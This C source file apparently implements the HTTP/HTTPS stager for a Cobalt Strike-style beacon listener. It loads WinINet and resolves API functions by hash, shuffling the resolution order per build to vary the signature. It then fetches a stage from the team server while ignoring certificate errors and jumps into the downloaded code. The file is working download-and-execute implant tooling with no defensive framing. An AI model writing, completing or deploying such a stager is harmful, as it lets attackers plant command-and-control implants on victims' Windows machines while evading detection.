/* stagers/http.c - what an x86 or x64 windows/beacon_http or beacon_https
 * listener stages with, and what a foreign reverse_http / reverse_https
 * listener stages with (that one's stage carries its own decoder, so the
 * mode record says raw and stg_go calls what arrived).
 *
 * WinINet, one request: InternetOpenA with the profile's user agent,
 * InternetConnectA to the stager host, HttpOpenRequestA GET on the stager
 * URI with the flags the team server worked out (GenericHTTPStager
 * .getConnectionFlags there), HttpSendRequestA with the profile's other
 * headers, then InternetReadFile into the stage buffer until nothing more
 * comes. The profile may put a preamble in front of the stage
 * (.http-stager.server.output prepend): the skip record says how many bytes
 * that is. HTTPS ignores an unknown CA and a wrong name or date on the
 * certificate - the listener's is our own.
 *
 * The team server registers the stage on two URIs and picks by checksum: a
 * request for a URI whose sum is 92 gets the x86 stage, 93 the x64 one
 * (cloudstrike/WebServer). The stager does not know that; it asks for its
 * own URI. */

typedef void * (__stdcall *STG_INTERNETOPENA)(const char *, unsigned long, const char *, const char *, unsigned long);
typedef void * (__stdcall *STG_INTERNETCONNECTA)(void *, const char *, unsigned short, const char *, const char *, unsigned long, unsigned long, STG_PTR);
typedef void * (__stdcall *STG_HTTPOPENREQUESTA)(void *, const char *, const char *, const char *, const char *, const char **, unsigned long, STG_PTR);
typedef int   (__stdcall *STG_HTTPSENDREQUESTA)(void *, const char *, int, const char *, unsigned long);
typedef int   (__stdcall *STG_INTERNETREADFILE)(void *, void *, unsigned long, unsigned long *);
typedef int   (__stdcall *STG_INTERNETSETOPTIONA)(void *, unsigned long, void *, unsigned long);

unsigned long stg_run(struct stg * s) {
    STG_INTERNETOPENA      InternetOpenA;
    STG_INTERNETCONNECTA   InternetConnectA;
    STG_HTTPOPENREQUESTA   HttpOpenRequestA;
    STG_HTTPSENDREQUESTA   HttpSendRequestA;
    STG_INTERNETREADFILE   InternetReadFile;
#ifdef STG_SSL
    STG_INTERNETSETOPTIONA InternetSetOptionA;
#endif
    STG_PTR win;
    void * hnet, * hcon, * hreq;
    unsigned long got;
#ifdef STG_SSL
    unsigned long sec;
#endif
    char mod[8], verb[4];

    ((unsigned long *)mod)[0] = STG_W4('w', 'i', 'n', 'i');   /* wininet */
    ((unsigned long *)mod)[1] = STG_W4('n', 'e', 't', 0);
    ((unsigned long *)verb)[0] = STG_W4('G', 'E', 'T', 0);    /* GET */
    /* LoadLibraryA's return IS the module's base address: no walk of the
     * loader's list for this one */
    win = (STG_PTR)s->LoadLibraryA(mod);
    if (win == 0)
        return STG_E_MODULE;
#if STG_S_ORDER == 0
    InternetOpenA    = (STG_INTERNETOPENA)stg_export(win, STG_H_InternetOpenA);
    InternetConnectA = (STG_INTERNETCONNECTA)stg_export(win, STG_H_InternetConnectA);
    HttpOpenRequestA = (STG_HTTPOPENREQUESTA)stg_export(win, STG_H_HttpOpenRequestA);
    HttpSendRequestA = (STG_HTTPSENDREQUESTA)stg_export(win, STG_H_HttpSendRequestA);
    InternetReadFile = (STG_INTERNETREADFILE)stg_export(win, STG_H_InternetReadFile);
#elif STG_S_ORDER == 1
    InternetReadFile = (STG_INTERNETREADFILE)stg_export(win, STG_H_InternetReadFile);
    HttpSendRequestA = (STG_HTTPSENDREQUESTA)stg_export(win, STG_H_HttpSendRequestA);
    HttpOpenRequestA = (STG_HTTPOPENREQUESTA)stg_export(win, STG_H_HttpOpenRequestA);
    InternetConnectA = (STG_INTERNETCONNECTA)stg_export(win, STG_H_InternetConnectA);
    InternetOpenA    = (STG_INTERNETOPENA)stg_export(win, STG_H_InternetOpenA);
#else
    HttpOpenRequestA = (STG_HTTPOPENREQUESTA)stg_export(win, STG_H_HttpOpenRequestA);
    InternetOpenA    = (STG_INTERNETOPENA)stg_export(win, STG_H_InternetOpenA);
    InternetReadFile = (STG_INTERNETREADFILE)stg_export(win, STG_H_InternetReadFile);
    InternetConnectA = (STG_INTERNETCONNECTA)stg_export(win, STG_H_InternetConnectA);
    HttpSendRequestA = (STG_HTTPSENDREQUESTA)stg_export(win, STG_H_HttpSendRequestA);
#endif
#ifdef STG_SSL
    InternetSetOptionA = (STG_INTERNETSETOPTIONA)stg_export(win, STG_H_InternetSetOptionA);
#endif
    /* every one of them found, or none of them is used: the AND of a set of
     * addresses is 0 only when one of them is */
    if (!((STG_PTR)(void *)InternetOpenA & (STG_PTR)(void *)InternetConnectA & (STG_PTR)(void *)HttpOpenRequestA
          & (STG_PTR)(void *)HttpSendRequestA & (STG_PTR)(void *)InternetReadFile
#ifdef STG_SSL
          & (STG_PTR)(void *)InternetSetOptionA
#endif
          ))
        return STG_E_API;

#if STG_S_RESERVE == 0
    s->base = s->VirtualAlloc(0, STG_RESERVE, STG_MEM_RESERVE, STG_PAGE_NOACCESS);
    hnet = InternetOpenA(s->text + STG_O_UA, 0, 0, 0, 0);
#else
    hnet = InternetOpenA(s->text + STG_O_UA, 0, 0, 0, 0);
    s->base = s->VirtualAlloc(0, STG_RESERVE, STG_MEM_RESERVE, STG_PAGE_NOACCESS);
#endif
    if (s->base == NULL)
        return stg_fail(s, STG_E_ALLOC);
    if (hnet == NULL)
        return stg_fail(s, STG_E_IO + 1);
    hcon = InternetConnectA(hnet, s->text + STG_O_HOST, (unsigned short)s->stg_port, 0, 0, 3, 0, 0);
    if (hcon == NULL)
        return stg_fail(s, STG_E_IO + 2);
    hreq = HttpOpenRequestA(hcon, verb, s->text + STG_O_URI, 0, 0, 0, s->stg_flags, 0);
    if (hreq == NULL)
        return stg_fail(s, STG_E_IO + 3);
#ifdef STG_SSL
    sec = 0x00003100UL;      /* SECURITY_FLAG_IGNORE_UNKNOWN_CA | _CERT_CN_INVALID | _CERT_DATE_INVALID */
    InternetSetOptionA(hreq, 31, &sec, 4);
#endif
    /* the other headers, each "Name: value\r\n"; an empty string adds none */
    if (!HttpSendRequestA(hreq, s->text + STG_O_HEADERS, s->text[STG_O_HEADERS] ? -1 : 0, 0, 0))
        return stg_fail(s, STG_E_IO + 4);
    for (;;) {
        if (!stg_commit(s))
            return stg_fail(s, STG_E_ALLOC);
        if (!InternetReadFile(hreq, s->base + s->fill, STG_CHUNK, &got))
            return stg_fail(s, STG_E_IO + 5);
        if (got == 0)
            break;
        s->fill += got;
        if (s->fill + STG_CHUNK > STG_RESERVE)
            return stg_fail(s, STG_E_STAGE);
    }
    if (s->fill <= s->stg_skip)
        return stg_fail(s, STG_E_SHORT);
    return stg_go(s, s->base + s->stg_skip);
}
